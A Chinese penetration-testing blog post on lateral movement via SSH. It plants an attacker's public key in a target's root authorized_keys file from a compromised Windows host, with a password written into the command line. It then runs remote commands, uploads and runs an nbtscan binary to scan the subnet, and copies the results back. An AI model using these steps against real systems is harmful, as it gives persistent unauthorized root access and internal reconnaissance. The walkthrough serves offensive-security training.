---
title: 横向-跨平台横向– SSH [Linux] - 渗透测试中心
url: https://www.cnblogs.com/backlion/p/24070552
source: 博客园 - 渗透测试中心
date: 2026-12-24
fetch_date: 2026-12-25T08:18:11.770475
---

# 横向-跨平台横向– SSH [Linux] - 渗透测试中心

* [![博客园logo](//assets.cnblogs.com/logo.svg)](https://www.cnblogs.com/ "开发者的网上家园")
* [会员](https://cnblogs.vip/)
* [周边](https://cnblogs.vip/store)
* [新闻](https://news.cnblogs.com/)
* [博问](https://q.cnblogs.com/)
* [闪存](https://ing.cnblogs.com/)
* [赞助商](https://www.cnblogs.com/cmt/p/19316348)
* [Chat2DB](https://chat2db-ai.com/)

* ![搜索](//assets.cnblogs.com/icons/search.svg)
  ![搜索](//assets.cnblogs.com/icons/enter.svg)
  + ![搜索](//assets.cnblogs.com/icons/search.svg)

    所有博客
  + ![搜索](//assets.cnblogs.com/icons/search.svg)

    当前博客
* [![写随笔](//assets.cnblogs.com/icons/newpost.svg)](https://i.cnblogs.com/EditPosts.aspx?opt=1 "写随笔")
  [![我的博客](//assets.cnblogs.com/icons/myblog.svg)](https://www.cnblogs.com/my "我的博客")
  [![短消息](//assets.cnblogs.com/icons/message.svg)](https://msg.cnblogs.com/ "短消息")
  ![简洁模式](//assets.cnblogs.com/icons/lite-mode-on.svg)

  [![用户头像](//assets.cnblogs.com/icons/avatar-default.svg)](https://home.cnblogs.com/)

  [我的博客](https://www.cnblogs.com/my)
  [我的园子](https://home.cnblogs.com/)
  [账号设置](https://account.cnblogs.com/settings/account)
  [会员中心](https://vip.cnblogs.com/my)
  简洁模式 ...
  退出登录

  [注册](https://account.cnblogs.com/signup)
  登录

[![返回主页](/skins/custom/images/logo.gif)](https://www.cnblogs.com/backlion/)

# [渗透测试中心](https://www.cnblogs.com/backlion)

##

* [博客园](https://www.cnblogs.com/)
* [首页](https://www.cnblogs.com/backlion/)
* [新随笔](https://i.cnblogs.com/EditPosts.aspx?opt=1)
* [联系](https://msg.cnblogs.com/send/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95%E4%B8%AD%E5%BF%83)
* [管理](https://i.cnblogs.com/)
* 订阅
  [![订阅](/skins/coffee/images/xml.gif)](https://www.cnblogs.com/backlion/rss/)

# [横向-跨平台横向– SSH [Linux]](https://www.cnblogs.com/backlion/p/24070552 "发布于 2026-12-24 21:42")

## x01 先在本地 linux 生成密钥对, /root/.ssh 目录下会新增两个文件, id\_rsa(私钥),id\_rsa.pub(公钥)

1. # ssh-keygen -t rsa -P "" -f ~/.ssh/id\_rsa
2. # ls -al /root/.ssh/
3. # cp /root/.ssh/id\_rsa.pub /home/k01/Desktop/
4. # chmod 777 /home/k01/Desktop/id\_rsa.pub

## 0x02 将公钥上传至 Linux 目标机

1. 在内网 Win 目标机 cmd 下上传公钥到内网其它 linux 目标机,并将其保存到/root/.ssh/目录下, 文件名改为 authorized\_keys
2. 注, 如目标已事先存在 authorized\_keys 文件, 直接往最后追加即可,记得把最后的机器名去掉
3. # echo y | pscp.exe -pw admin!@#45 -P 22 E:\横向\id\_rsa.pub root@172.23.119.206:/root/.ssh/authorized\_keys

![](https://img2024.cnblogs.com/blog/1049983/202612/1049983-20261224214238471-1085542424.png)

## 0x03 远程非交互命令执行

# ssh -t -o "StrictHostKeyChecking no" root@172.23.119.206 'w' 可回显

![](https://img2024.cnblogs.com/blog/1049983/202612/1049983-20261224214239244-985277321.jpg)

## 0x04 远程非交互 文件上传,下载

1. 文件上传
 # scp -P 22 -r /root/nbtscan64 root@172.23.119.206:/usr/tmp/nmb
2.文件下载
 # ssh -t -o "StrictHostKeyChecking no" root@172.23.119.206 'chmod +x /usr/tmp/nmb'
# ssh -t -o "StrictHostKeyChecking no" root@172.23.119.206 '/usr/tmp/nmb 172.23.119.0/24 > /root/wins.txt'
# scp -P 22 -r root@172.23.119.206:/root/wins.txt /root/windows.txt

![](https://img2024.cnblogs.com/blog/1049983/202612/1049983-20261224214239927-1857715959.jpg)

注, 以上所有操作,均可直接挂代理操作

[来自为知笔记(Wiz)](http://www.wiz.cn/i/86eb9c97 "来自为知笔记(Wiz)")

posted @
2026-12-24 21:42
[渗透测试中心](https://www.cnblogs.com/backlion)
阅读(12)
评论(0)

收藏
[举报](https://report.cnblogs.com?targetLink=https%3A%2F%2Fwww.cnblogs.com%2Fbacklion%2Fp%2F24070552&targetId=24070552&targetType=0)

刷新页面[返回顶部](#top)

[![](https://img2024.cnblogs.com/blog/35695/202612/35695-20261214222148999-278078143.jpg)](https://www.corexpertdata.com/x/tfbky_bkybanner)

### 公告

[博客园](https://www.cnblogs.com/)
  ©  2004-2026

[![](//assets.cnblogs.com/images/ghs.png)浙公网安备 33010602011771号](http://www.beian.gov.cn/portal/registerSystemInfo?recordcode=33010602011771)
[浙ICP备2021040463号-3](https://beian.miit.gov.cn)